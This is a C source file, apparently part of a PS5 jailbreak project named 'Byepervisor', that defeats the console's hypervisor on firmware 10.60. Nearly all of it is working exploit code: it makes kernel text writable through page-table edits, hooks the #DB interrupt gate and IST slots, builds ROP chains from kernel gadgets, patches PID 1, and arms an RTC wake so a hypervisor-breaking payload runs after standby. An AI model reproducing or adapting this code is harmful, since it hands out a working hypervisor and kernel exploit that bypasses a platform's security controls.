// 10.60 GameOS-return carrier. Layout and 16-CPU IST fallbacks follow
// ps5-linux-loader/source/hv_defeat_1160.c (GPL-3.0); no Linux takeover hooks.
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <pthread.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <ps5/kernel.h>
#include "kdlsym.h"
#include "khook.h"
#include "paging.h"
#include "util.h"
extern unsigned char break_hv[];
extern unsigned int break_hv_len;
extern int send_1060_result(const char *result);
int sceSystemStateMgrEnterStandby(void);

#define AUTO_WAKE_DELAY_SECONDS 60U
#define MINI_SYSCORE_REPEAT_CHECK_VA 0x401915ULL
#define MINI_SYSCORE_REPEAT_BRANCH_OFFSET 12U
#define ACPI_OS_READ_PORT_OFFSET 0x906b80ULL
#define ACPI_OS_WRITE_PORT_OFFSET 0x906bb0ULL
#define ACPI_ENABLE_EVENT_OFFSET 0x6beca0ULL
#define ACPI_CLEAR_EVENT_OFFSET 0x6bed50ULL

#define NCPU 16
#define AP_PA 0x3ffff000ULL
#define CAVE_ORACLE 0x440ULL
#define CAVE_FALLBACK 0x1400ULL
#define CAVE_SOURCE 0x2800ULL
#define CAVE_SAVE 0x3000ULL
#define CAVE_STASH 0x3400ULL
#define CAVE_STATE 0x3000ULL
#define STATE_ARMED 0x493950524f444152ULL
#define AP_MODE 0x313631312d504142ULL
#define MARK_ENTERED 0x454e544552454431ULL
#define MARK_STRIKE 0x31454b4952545356ULL
#define MARK_DONE 0x444f4e452d415031ULL
#define CHAIN_MARK 0x434841494e2d3031ULL
#define TSS_SLOT(base, cpu) ((base) + (uint64_t)(cpu) * 0x68 + 0x4c)

static char g_arm_report[256];

static void *send_arm_report_thread(void *unused)
{
  (void)unused;
  if (send_1060_result(g_arm_report) != 0)
    printf("10.60 arm result listener was not collected before suspend\n");
  return NULL;
}

static void send_arm_report_async(const char *report)
{
  pthread_t thread;

  snprintf(g_arm_report, sizeof(g_arm_report), "%s", report);
  if (pthread_create(&thread, NULL, send_arm_report_thread, NULL) == 0)
    pthread_detach(thread);
  else
    printf("10.60 could not start async arm-report thread\n");
}



static int readq(uint64_t va, uint64_t *out);

static int process_va_to_pa(uint64_t proc, uint64_t va, uint64_t *pa)
{
  static const int shifts[] = { 39, 30, 21, 12 };
  uint64_t vmspace, pmap, table, entry;

  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + KERNEL_OFFSET_VMSPACE_VM_PMAP, &pmap) ||
      !pmap || readq(pmap + KERNEL_OFFSET_PMAP_PM_PML4, &table) || !table)
    return -1;

  for (int level = 0; level < 4; ++level) {
    uint64_t entry_addr = table + (((va >> shifts[level]) & 0x1ff) * 8);

    if (readq(entry_addr, &entry) || !(entry & 1))
      return -1;
    if (level == 1 && (entry & 0x80)) {
      *pa = (entry & 0x000fffffc0000000ULL) | (va & 0x3fffffff);
      return 0;
    }
    if (level == 2 && (entry & 0x80)) {
      *pa = (entry & 0x000fffffffe00000ULL) | (va & 0x1fffff);
      return 0;
    }
    if (level == 3) {
      *pa = (entry & 0x000ffffffffff000ULL) | (va & 0xfff);
      return 0;
    }
    table = kdldmap(entry & 0x000ffffffffff000ULL);
    if (!table)
      return -1;
  }
  return -1;
}

static int patch_mini_syscore_repeat_suspend(uint64_t *patch_pa)
{
  static const uint8_t signature[] = {
      0xbf, 0x3e, 0x00, 0x00, 0x00, 0xe8, 0xa1,
      0x59, 0x02, 0x00, 0x85, 0xc0, 0x74, 0x11,
  };
  uint64_t proc = kernel_get_proc(1);
  uint64_t pa;
  uint8_t actual[sizeof(signature)];
  uint8_t branch = 0xeb, verify = 0;

  *patch_pa = 0;
  if (!proc) {
    printf("10.60 auto-wake: PID 1 proc unavailable\n");
    return -1;
  }
  if (process_va_to_pa(proc, MINI_SYSCORE_REPEAT_CHECK_VA, &pa) != 0) {
    printf("10.60 auto-wake: PID 1 mini-syscore VA translation failed\n");
    return -2;
  }
  if (kernel_copyout(kdldmap(pa), actual, sizeof(actual)) != 0) {
    printf("10.60 auto-wake: PID 1 mini-syscore signature read failed\n");
    return -3;
  }
  if (memcmp(actual, signature, sizeof(signature)) != 0) {
    printf("10.60 auto-wake: PID 1 signature mismatch: "
           "%02x%02x%02x%02x %02x%02x%02x%02x "
           "%02x%02x%02x%02x%02x%02x\n",
           actual[0], actual[1], actual[2], actual[3],
           actual[4], actual[5], actual[6], actual[7],
           actual[8], actual[9], actual[10], actual[11],
           actual[12], actual[13]);
    return -4;
  }

  pa += MINI_SYSCORE_REPEAT_BRANCH_OFFSET;
  if (kernel_copyin(&branch, kdldmap(pa), sizeof(branch)) != 0 ||
      kernel_copyout(kdldmap(pa), &verify, sizeof(verify)) != 0 ||
      verify != branch)
    return -5;

  *patch_pa = pa;
  printf("10.60 auto-wake: patched mini-syscore PID 1 branch=%lx\n", pa);
  return 0;
}

static int restore_mini_syscore_repeat_suspend(uint64_t patch_pa)
{
  uint8_t current = 0, branch = 0x74, verify = 0;
  uint64_t va;

  if (!patch_pa)
    return -1;
  va = kdldmap(patch_pa);
  if (!va || kernel_copyout(va, &current, sizeof(current)) != 0 ||
      current != 0xeb ||
      kernel_copyin(&branch, va, sizeof(branch)) != 0 ||
      kernel_copyout(va, &verify, sizeof(verify)) != 0 ||
      verify != branch)
    return -1;
  printf("10.60 auto-wake: restored mini-syscore repeat branch\n");
  return 0;
}


static int readk(uint64_t va, void *out, size_t len)
{
  return kernel_copyout(va, out, len);
}
static int writek(uint64_t va, const void *in, size_t len)
{
  return kernel_copyin(in, va, len);
}
static int readq(uint64_t va, uint64_t *out)
{
  return readk(va, out, sizeof(*out));
}
static int writeq(uint64_t va, uint64_t value)
{
  return writek(va, &value, sizeof(value));
}
static int checked_write(uint64_t va, const void *data, size_t len)
{
  uint8_t verify[0x400];
  if (len > sizeof(verify) || writek(va, data, len) ||
      readk(va, verify, len))
    return -1;
  return memcmp(verify, data, len) ? -1 : 0;
}
static int checked_q(uint64_t va, uint64_t value)
{
  uint64_t actual;
  return writeq(va, value) || readq(va, &actual) || actual != value ? -1 : 0;
}

#define RTC_CHAIN_SCRATCH_OFFSET 0x4000ULL
#define RTC_DATA_OFFSET 0x3600ULL
#define RTC_MARKER_OFFSET 0x38f0ULL
#define RTC_CHAIN_MARK 0x5254432d43414c4cULL
#define RTC_PORT_INDEX 0x70U
#define RTC_PORT_DATA 0x71U
#define RTC_REG_SECONDS 0x00U
#define RTC_REG_SECONDS_ALARM 0x01U
#define RTC_REG_MINUTES 0x02U
#define RTC_REG_MINUTES_ALARM 0x03U
#define RTC_REG_HOURS 0x04U
#define RTC_REG_HOURS_ALARM 0x05U
#define RTC_REG_STATUS_B 0x0bU
#define RTC_REG_STATUS_C 0x0cU
#define RTC_STATUS_B_24H 0x02U
#define RTC_STATUS_B_BINARY 0x04U
#define RTC_STATUS_B_AIE 0x20U
#define RTC_STATUS_B_SET 0x80U
#define ACPI_EVENT_RTC 4U

typedef struct {
  uint8_t status_b;
  uint8_t seconds_alarm;
  uint8_t minutes_alarm;
  uint8_t hours_alarm;
} rtc_saved_t;

static int getuid_hook_target(uint64_t *target)
{
  uint64_t proc, vector, table, count;

  proc = kernel_get_proc(getpid());
  if (!target || !proc || readq(proc + 0xa00, &vector) || !vector ||
      readq(vector, &count) || count != 734 ||
      readq(vector + 8, &table) || !table ||
      readq(table + (uint64_t)SYS_getuid * 0x30 + 8, target) ||
      *target < ktext(0) || *target >= KERNEL_ADDRESS_DATA_BASE)
    return -1;
  return 0;
}

static int execute_kernel_chain(uint64_t cave, uint64_t idt, uint64_t tss,
                                kh_chain_t *chain)
{
  khook_t hook;
  uint64_t target, marker = 0;
  int rc;

  if (!chain || getuid_hook_target(&target) ||
      checked_q(cave + RTC_MARKER_OFFSET, 0) ||
      kh_chain_store(chain, cave + RTC_MARKER_OFFSET, RTC_CHAIN_MARK) ||
      chain->err ||
      kh_init(&hook, readk, writek, ktext(0),
              cave + RTC_CHAIN_SCRATCH_OFFSET, 6))
    return -1;
  hook.tss_stride = 0x68;
  hook.oneshot = 1;
  kh_set_tables(&hook, idt, tss);
  kh_set_core(&hook, 0);
  kh_set_hook_target(&hook, target);
  kh_set_resume_rsi(&hook, 0);
  kh_set_resume_rdx(&hook, 0);
  rc = kh_install(&hook, chain);
  if (rc)
    return rc;
  kh_trigger(&hook);
  (void)syscall(SYS_getuid);
  rc = readq(cave + RTC_MARKER_OFFSET, &marker);
  if (kh_restore(&hook) != 0)
    return -2;
  return rc == 0 && marker == RTC_CHAIN_MARK ? 0 : -3;
}

static void rtc_chain_write(kh_chain_t *chain, uint32_t reg, uint32_t value)
{
  kh_chain_call(chain, ktext(ACPI_OS_WRITE_PORT_OFFSET), 3,
                RTC_PORT_INDEX, reg, 8);
  kh_chain_call(chain, ktext(ACPI_OS_WRITE_PORT_OFFSET), 3,
                RTC_PORT_DATA, value, 8);
}

static void rtc_chain_read(kh_chain_t *chain, uint64_t destination,
                           uint32_t reg)
{
  kh_chain_call(chain, ktext(ACPI_OS_WRITE_PORT_OFFSET), 3,
                RTC_PORT_INDEX, reg, 8);
  kh_chain_call(chain, ktext(ACPI_OS_READ_PORT_OFFSET), 3,
                RTC_PORT_DATA, destination, 8);
}

static int rtc_decode(uint8_t value, int binary)
{
  return binary ? value : (value & 0xf) + ((value >> 4) & 0xf) * 10;
}

static uint8_t rtc_encode(int value, int binary)
{
  return binary ? (uint8_t)value :
      (uint8_t)(((value / 10) << 4) | (value % 10));
}

static int arm_hardware_rtc_wake(uint64_t cave, uint64_t idt, uint64_t tss,
                                 unsigned delay_seconds,
                                 rtc_saved_t *saved)
{
  uint8_t chain_bytes[0x800];
  kh_chain_t chain;
  uint64_t raw[8] = {0};
  uint64_t data = cave + RTC_DATA_OFFSET;
  int binary, hour24, second, minute, hour, total;
  uint8_t alarm_second, alarm_minute, alarm_hour, status_b;

  for (unsigned i = 0; i < 8; ++i)
    if (checked_q(data + (uint64_t)i * 8, 0))
      return -1;
  kh_chain_init(&chain, chain_bytes, sizeof(chain_bytes));
  rtc_chain_read(&chain, data + 0x00, RTC_REG_STATUS_B);
  rtc_chain_read(&chain, data + 0x08, RTC_REG_SECONDS);
  rtc_chain_read(&chain, data + 0x10, RTC_REG_MINUTES);
  rtc_chain_read(&chain, data + 0x18, RTC_REG_HOURS);
  rtc_chain_read(&chain, data + 0x20, RTC_REG_SECONDS_ALARM);
  rtc_chain_read(&chain, data + 0x28, RTC_REG_MINUTES_ALARM);
  rtc_chain_read(&chain, data + 0x30, RTC_REG_HOURS_ALARM);
  rtc_chain_read(&chain, data + 0x38, RTC_REG_SECONDS);
  if (execute_kernel_chain(cave, idt, tss, &chain))
    return -2;
  for (unsigned i = 0; i < 8; ++i)
    if (readq(data + (uint64_t)i * 8, &raw[i]))
      return -3;
  if (((uint8_t)raw[1] & 0x7f) != ((uint8_t)raw[7] & 0x7f))
    return -4;

  status_b = (uint8_t)raw[0];
  binary = (status_b & RTC_STATUS_B_BINARY) != 0;
  hour24 = (status_b & RTC_STATUS_B_24H) != 0;
  second = rtc_decode((uint8_t)raw[1] & 0x7f, binary);
  minute = rtc_decode((uint8_t)raw[2] & 0x7f, binary);
  if (hour24) {
    hour = rtc_decode((uint8_t)raw[3] & 0x7f, binary);
  } else {
    uint8_t raw_hour = (uint8_t)raw[3];
    hour = rtc_decode(raw_hour & 0x7f, binary) % 12;
    if (raw_hour & 0x80)
      hour += 12;
  }
  if (second > 59 || minute > 59 || hour > 23)
    return -5;

  total = (hour * 3600 + minute * 60 + second +
           (int)delay_seconds) % 86400;
  second = total % 60;
  minute = total / 60 % 60;
  hour = total / 3600;
  alarm_second = rtc_encode(second, binary);
  alarm_minute = rtc_encode(minute, binary);
  if (hour24) {
    alarm_hour = rtc_encode(hour, binary);
  } else {
    int hour12 = hour % 12;
    if (hour12 == 0)
      hour12 = 12;
    alarm_hour = rtc_encode(hour12, binary);
    if (hour >= 12)
      alarm_hour |= 0x80;
  }

  kh_chain_init(&chain, chain_bytes, sizeof(chain_bytes));
  rtc_chain_write(&chain, RTC_REG_STATUS_B,
                  (status_b | RTC_STATUS_B_SET) & ~RTC_STATUS_B_AIE);
  rtc_chain_write(&chain, RTC_REG_SECONDS_ALARM, alarm_second);
  rtc_chain_write(&chain, RTC_REG_MINUTES_ALARM, alarm_minute);
  rtc_chain_write(&chain, RTC_REG_HOURS_ALARM, alarm_hour);
  rtc_chain_read(&chain, data + 0x20, RTC_REG_STATUS_C);
  rtc_chain_write(&chain, RTC_REG_STATUS_B,
                  status_b | RTC_STATUS_B_AIE);
  kh_chain_call(&chain, ktext(ACPI_ENABLE_EVENT_OFFSET), 2,
                ACPI_EVENT_RTC, 0, 0);
  if (execute_kernel_chain(cave, idt, tss, &chain))
    return -6;

  saved->status_b = status_b;
  saved->seconds_alarm = (uint8_t)raw[4];
  saved->minutes_alarm = (uint8_t)raw[5];
  saved->hours_alarm = (uint8_t)raw[6];
  printf("10.60 hardware wake: CMOS %02d:%02d:%02d status_b=%02x\n",
         hour, minute, second, status_b);
  return 0;
}

static int disarm_hardware_rtc_wake(uint64_t cave, uint64_t idt,
                                    uint64_t tss, const rtc_saved_t *saved)
{
  uint8_t chain_bytes[0x500];
  kh_chain_t chain;

  kh_chain_init(&chain, chain_bytes, sizeof(chain_bytes));
  rtc_chain_write(&chain, RTC_REG_STATUS_B,
                  (saved->status_b | RTC_STATUS_B_SET) &
                  ~RTC_STATUS_B_AIE);
  rtc_chain_write(&chain, RTC_REG_SECONDS_ALARM, saved->seconds_alarm);
  rtc_chain_write(&chain, RTC_REG_MINUTES_ALARM, saved->minutes_alarm);
  rtc_chain_write(&chain, RTC_REG_HOURS_ALARM, saved->hours_alarm);
  rtc_chain_write(&chain, RTC_REG_STATUS_B, saved->status_b);
  rtc_chain_read(&chain, cave + RTC_DATA_OFFSET + 0x40, RTC_REG_STATUS_C);
  kh_chain_call(&chain, ktext(ACPI_CLEAR_EVENT_OFFSET), 1,
                ACPI_EVENT_RTC, 0, 0);
  return execute_kernel_chain(cave, idt, tss, &chain);
}

// Walk the live kernel CR3 directly: the SDK's 13.x recursive-map globals
// are not supplied by the 10.60 offset table.
static int make_ap_executable(uint64_t cr3, uint64_t dmap)
{
  uint64_t table = cr3;
  const uint64_t va = dmap + AP_PA;
  for (int level = 0; level < 4; ++level) {
    uint64_t entry, addr = dmap + (table & 0x000ffffffffff000ULL) +
                           (((va >> (39 - level * 9)) & 0x1ff) * 8);
    if (readq(addr, &entry) || !(entry & 1))
      return -1;
    if (entry & (1ULL << 63)) {
      entry &= ~(1ULL << 63);
      if (checked_q(addr, entry))
        return -1;
    }
    if ((level == 1 || level == 2) && (entry & 0x80))
      return 0;
    if (level == 3)
      return 0;
    table = entry;
  }
  return -1;
}

static int enable_kernel_text_writes(uint64_t cr3, uint64_t dmap)
{
  const uint64_t end = KERNEL_ADDRESS_DATA_BASE;
  uint64_t va = ktext(0);

  if (!va || end <= va)
    return -1;

  while (va < end) {
    uint64_t entry, table = cr3;

    // Resolve the PML4E and PDPTE, then retain the PDE address so one walk
    // covers every 4 KiB page in this 2 MiB region.
    for (int level = 0; level < 2; ++level) {
      uint64_t entry_addr =
          dmap + (table & 0x000ffffffffff000ULL) +
          (((va >> (39 - level * 9)) & 0x1ff) * 8);
      if (readq(entry_addr, &entry) || !(entry & 1) ||
          (level == 1 && (entry & 0x80)))
        return -1;
      table = entry;
    }

    uint64_t pde_addr =
        dmap + (table & 0x000ffffffffff000ULL) +
        (((va >> 21) & 0x1ff) * 8);
    uint64_t pde;
    if (readq(pde_addr, &pde) || !(pde & 1))
      return -1;

    uint64_t writable_pde = pde;
    CLEAR_PDE_BIT(writable_pde, XOTEXT);
    SET_PDE_BIT(writable_pde, RW);
    if (writable_pde != pde && checked_q(pde_addr, writable_pde))
      return -1;

    uint64_t region_end = (va + 0x200000) & ~0x1fffffULL;
    if (region_end > end)
      region_end = end;
    if (pde & 0x80) {
      va = region_end;
      continue;
    }

    uint64_t pt = pde & 0x000ffffffffff000ULL;
    while (va < region_end) {
      uint64_t pte_addr = dmap + pt + (((va >> 12) & 0x1ff) * 8);
      uint64_t pte;
      if (readq(pte_addr, &pte) || !(pte & 1))
        return -1;
      uint64_t writable_pte = pte;
      CLEAR_PDE_BIT(writable_pte, XOTEXT);
      SET_PDE_BIT(writable_pte, RW);
      if (writable_pte != pte && checked_q(pte_addr, writable_pte))
        return -1;
      va += 0x1000;
    }
  }
  return 0;
}


static int restore_ists(uint64_t tss, const uint64_t saved[NCPU])
{
  int failed = 0;
  for (int i = 0; i < NCPU; ++i)
    failed |= writeq(TSS_SLOT(tss, i), saved[i]) != 0;
  for (int i = 0; i < NCPU; ++i) {
    uint64_t actual;
    failed |= readq(TSS_SLOT(tss, i), &actual) != 0 || actual != saved[i];
  }
  return failed ? -1 : 0;
}

static int validate_tss(uint64_t tss, int db_ist, uint64_t saved[NCPU])
{
  uint64_t rsp[NCPU], db_stack[NCPU];
  for (int cpu = 0; cpu < NCPU; ++cpu) {
    uint64_t base = tss + (uint64_t)cpu * 0x68;
    if (readq(base + 4, &rsp[cpu]) ||
        readq(base + 0x24 + (db_ist - 1) * 8, &db_stack[cpu]) ||
        readq(TSS_SLOT(tss, cpu), &saved[cpu]) ||
        (rsp[cpu] >> 47) != 0x1ffff || !db_stack[cpu] || saved[cpu])
      return -1;
    for (int prior = 0; prior < cpu; ++prior)
      if (rsp[cpu] == rsp[prior] || db_stack[cpu] == db_stack[prior])
        return -1;
  }
  return 0;
}

static int stage_fallbacks(uint64_t cave)
{
  for (int cpu = 1; cpu < NCPU; ++cpu) {
    uint64_t va = cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100;
    uint8_t chain[0x100] = {0};
    uint64_t iret = kgadget(KERNEL_GADGET_IRETQ);
    uint64_t pop_rsp = kgadget(KERNEL_GADGET_POP_RSP);
    uint64_t trampoline = va + 0x20;
    memcpy(chain + 0x20, &iret, 8);
    memcpy(chain + 0x50, &pop_rsp, 8);
    memcpy(chain + 0x58, &trampoline, 8);
    if (checked_write(va, chain, sizeof(chain)))
      return -1;
  }
  return 0;
}

static int check_results(uint64_t cave, uint64_t tss,
                         const uint64_t saved[NCPU], uint64_t gate_lo,
                         uint64_t gate_hi)
{
  uint64_t result[8], detail[7], gate[2];
  if (readk(cave + CAVE_ORACLE, result, sizeof(result)))
    return -1;
  if (result[3] != MARK_DONE)
    return 0; // not yet resumed / AP still executing
  if (readk(cave + CAVE_STASH, detail, sizeof(detail)) ||
      readk(kdlsym(KERNEL_SYM_IDT_ARRAY) + 16, gate, sizeof(gate)))
    return -1;
  // A failed AP scan still requires IST cleanup. Never restore until the
  // original #DB gate is back, otherwise ordinary debug traps may fault.
  if (gate[0] != gate_lo || gate[1] != gate_hi)
    return -2;
  int cleanup_error = restore_ists(tss, saved);
  if (!cleanup_error)
    cleanup_error = checked_q(cave + CAVE_STATE, 0);
  if (cleanup_error)
    return -3;
  if (result[0] != MARK_ENTERED || result[1] != MARK_STRIKE ||
      result[5] || result[6] != NCPU || result[7] != NCPU ||
      detail[0] || detail[2] != 1 || detail[3] != NCPU ||
      detail[5] != NCPU || detail[6] != NCPU) {
    printf("10.60 AP failed: error=%lu self=%lu targets=%lu written=%lu verified=%lu\n",
           detail[0], detail[2], detail[3], detail[5], detail[6]);
    return -4;
  }
  printf("10.60 AP verified: 16/16 VMCBs; all IST6 slots restored\n");
  notifyf("Byepervisor 10.60: 16/16 VMCBs; all IST6 slots restored");
  return 1;
}

int hv1060_run(void)
{
  uint64_t proc, vmspace, pmap, pml4, cr3, dmap, gate[2], saved[NCPU];
  uint64_t cave = kdlsym(KERNEL_SYM_DATA_CAVE);
  uint64_t tss = kdlsym(KERNEL_SYM_COMMON_TSS);
  uint64_t idt = kdlsym(KERNEL_SYM_IDT_ARRAY);
  uint64_t oracle = cave + CAVE_ORACLE;
  uint64_t state;
  khook_t hook;
  kh_chain_t chain;
  uint8_t chain_buf[0x800], source[0x800] = {0};
  uint64_t armed_gate, armed_ist, expected_gate, pivot;
  uint64_t mini_patch_pa = 0;
  rtc_saved_t saved_rtc = {0};
  char arm_report[256];
  int autowake_rc = -1, mini_patch_rc = -1, rtc_armed = 0;
  int db_ist, r, rollback_error;

  if (kernel_get_fw_version() != 0x10600006 ||
      sceKernelGetMainSocId() != 0x840f80 ||
      !cave || !tss || !idt || break_hv_len == 0 ||
      break_hv_len > sizeof(source))
    return -1; // regular retail 10.60 only
  proc = kernel_get_proc(0);
  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + 0x1d8, &pmap) || !pmap ||
      readq(pmap + 0x20, &pml4) || readq(pmap + 0x28, &cr3) ||
      !pml4 || !cr3 || (pml4 >> 48) != 0xffff || (cr3 & 0xfff) ||
      cr3 >= 0x1000000000ULL || ((pml4 - cr3) & 0x3fff))
    return -2;
  dmap = pml4 - cr3;
  kdset_dmap_1060(dmap);
  // Mirror the original 13.x carrier's prerequisite for CPU affinity.
  if (kernel_set_ucred_authid(getpid(), 0x4800000000000007ULL))
    return -3;
  if (pin_to_core(0) || get_cpu_core() != 15 ||
      readk(idt + 16, gate, sizeof(gate)) ||
      !(gate[0] & (1ULL << 47)))
    return -3;
  if (readq(cave + CAVE_STATE, &state))
    return -4;
  if (state == STATE_ARMED) {
    // On restart, the gate and IST6 slots may still be hooked. Recover the
    // original values from the verified persistent save block.
    if (readq(cave + CAVE_SAVE + 8, &gate[0]) ||
        readq(cave + CAVE_SAVE + 16, &gate[1]) ||
        readk(cave + CAVE_SAVE + 0x18, saved, sizeof(saved)))
      return -4;
    for (;;) {
      r = check_results(cave, tss, saved, gate[0], gate[1]);
      if (r) return r == 1 ? 0 : r;
      sceKernelSleep(1);
    }
  }
  if (state != 0)
    return -5;
  db_ist = (gate[0] >> 32) & 7;
  // The pivot changes only the gate's low qword. Reject a descriptor whose
  // high half would differ before mutating any kernel state.
  if (db_ist < 1 ||
      gate[1] != (kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET) >> 32) ||
      validate_tss(tss, db_ist, saved))
    return -4;
  if (make_ap_executable(cr3, dmap))
    return -6;
  if (enable_kernel_text_writes(cr3, dmap))
    return -17;
  printf("10.60 kernel text is readable and writable after resume\n");
  memcpy(source, break_hv, break_hv_len);
  if (checked_write(cave + CAVE_SOURCE, source, 0x400) ||
      checked_write(cave + CAVE_SOURCE + 0x400, source + 0x400, 0x400) ||
      stage_fallbacks(cave))
    return -7;
  if (checked_q(oracle, 0) || checked_q(oracle + 0x08, 0) ||
      checked_q(oracle + 0x18, 0) || checked_q(oracle + 0x20, 0))
    return -8;
  for (int i = 0; i < 7; ++i)
    if (checked_q(cave + CAVE_STASH + (uint64_t)i * 8, 0))
      return -8;
  if (kh_init(&hook, readk, writek, ktext(0), cave, 6))
    return -9;
  hook.tss_stride = 0x68;
  hook.oneshot = 1;
  kh_set_tables(&hook, idt, tss);
  kh_set_core(&hook, 0);
  kh_set_hook_target(&hook, kdlsym(KERNEL_SYM_HV_MP_STARTUP_CALL));
  kh_set_resume_rsi(&hook, dmap + AP_PA);
  kh_set_resume_rdx(&hook, cr3);
  kh_chain_init(&chain, chain_buf, sizeof(chain_buf));
  kh_chain_store(&chain, idt + 16, gate[0]);
  kh_chain_store(&chain, oracle + 0x20, CHAIN_MARK);
  kh_chain_memcpy(&chain, dmap + AP_PA, cave + CAVE_SOURCE, 0x800);
  kh_chain_store(&chain, dmap + AP_PA + 0xf00,
                 kdlsym(KERNEL_SYM_MP_STARTUP_INIT_VECTOR));
  kh_chain_store(&chain, dmap + AP_PA + 0xf08, dmap);
  kh_chain_store(&chain, dmap + AP_PA + 0xf10, oracle);
  kh_chain_store(&chain, dmap + AP_PA + 0xf18, 0); // regular retail HV offset
  kh_chain_store(&chain, dmap + AP_PA + 0xf20, cave + CAVE_STASH);
  kh_chain_store(&chain, dmap + AP_PA + 0xf28, dmap + AP_PA);
  kh_chain_store(&chain, dmap + AP_PA + 0xf30, cr3);
  kh_chain_store(&chain, dmap + AP_PA + 0xf38, AP_MODE);
  if (chain.err || checked_q(cave + CAVE_SAVE + 8, gate[0]) ||
      checked_q(cave + CAVE_SAVE + 16, gate[1]))
    return -10;
  for (int i = 0; i < NCPU; ++i)
    if (checked_q(cave + CAVE_SAVE + 0x18 + (uint64_t)i * 8, saved[i]))
      return -10;
  if (checked_q(cave + CAVE_STATE, STATE_ARMED))
    return -10;
  for (int cpu = 1; cpu < NCPU; ++cpu)
    if (checked_q(TSS_SLOT(tss, cpu),
                  cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100 + 0x50)) {
      r = -11;
      goto rollback;
    }
  mini_patch_rc = patch_mini_syscore_repeat_suspend(&mini_patch_pa);
  if (mini_patch_rc != 0) {
    r = -18;
    goto rollback;
  }
  autowake_rc = arm_hardware_rtc_wake(cave, idt, tss,
                                       AUTO_WAKE_DELAY_SECONDS,
                                       &saved_rtc);
  if (autowake_rc == 0) {
    rtc_armed = 1;
  } else {
    notifyf("10.60 RTC wake setup failed (0x%x); exploit hook will still arm",
            autowake_rc);
  }
  r = kh_install(&hook, &chain);
  if (r) {
    r = -12;
    goto rollback;
  }
  kh_trigger(&hook);
  pivot = kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET);
  expected_gate = (pivot & 0xffff) | (gate[0] & 0xffff0000ULL) |
                  (6ULL << 32) | (0x8eULL << 40) |
                  (((pivot >> 16) & 0xffff) << 48);
  if (readq(idt + 16, &armed_gate) ||
      readq(TSS_SLOT(tss, 0), &armed_ist) ||
      readq(cave + CAVE_STATE, &state)) {
    notifyf("10.60 hook state unreadable; cold reboot required");
    return -14;
  }
  if (armed_gate != expected_gate || armed_ist != cave + 0x240 ||
      state != STATE_ARMED) {
    // With the original gate restored, #DB no longer uses IST6.
    if (armed_gate != gate[0] || restore_ists(tss, saved) ||
        checked_q(cave + CAVE_STATE, 0)) {
      notifyf("10.60 gate/IST mismatch; cold reboot required");
      return -15;
    }
    return -16;
  }
  snprintf(arm_report, sizeof(arm_report),
           "BYEPERVISOR_1060_ARMED gate=%016lx ist6=%016lx state=%016lx autowake=%d mini=%x rtc=%x\n",
           armed_gate, armed_ist, state, autowake_rc == 0, mini_patch_rc,
           autowake_rc);
  printf("%s", arm_report);
  send_arm_report_async(arm_report);
  if (rtc_armed)
    notifyf("Byepervisor 10.60 armed; hardware RTC wake in %us; rest in 3 seconds",
            AUTO_WAKE_DELAY_SECONDS);
  else
    notifyf("Byepervisor 10.60 armed; RTC wake unavailable; rest in 3 seconds");

  sleep(3);
  r = sceSystemStateMgrEnterStandby();
  if (r != 0) {
    notifyf("10.60 automatic rest request failed (0x%x); rolling back hook", r);
    goto rollback;
  }

  for (;;) {
    r = check_results(cave, tss, saved, gate[0], gate[1]);
    if (r) {
      int rtc_restore_rc = rtc_armed && (r == 1 || r == -4) ?
          disarm_hardware_rtc_wake(cave, idt, tss, &saved_rtc) : 0;
      int mini_restore_rc = mini_patch_pa ?
          restore_mini_syscore_repeat_suspend(mini_patch_pa) : 0;
      notifyf("10.60 hardware wake resume: rtc=0x%x mini=0x%x",
              rtc_restore_rc, mini_restore_rc);
      return r == 1 ? 0 : r;
    }
    sceKernelSleep(1);
  }
rollback:
  // kh_install may have changed either half of the gate before reporting
  // failure. Restore the original gate *before* clearing fallback ISTs.
  rollback_error = checked_q(idt + 24, gate[1]);
  rollback_error |= checked_q(idt + 16, gate[0]);
  rollback_error |= restore_ists(tss, saved);
  rollback_error |= checked_q(cave + CAVE_STATE, 0);
  if (mini_patch_pa)
    rollback_error |= restore_mini_syscore_repeat_suspend(mini_patch_pa);
  if (!rollback_error && rtc_armed)
    rollback_error |= disarm_hardware_rtc_wake(cave, idt, tss, &saved_rtc);
  if (rollback_error) {
    notifyf("10.60 hook rollback failed; cold reboot required");
    return -13;
  }
  return r;
}
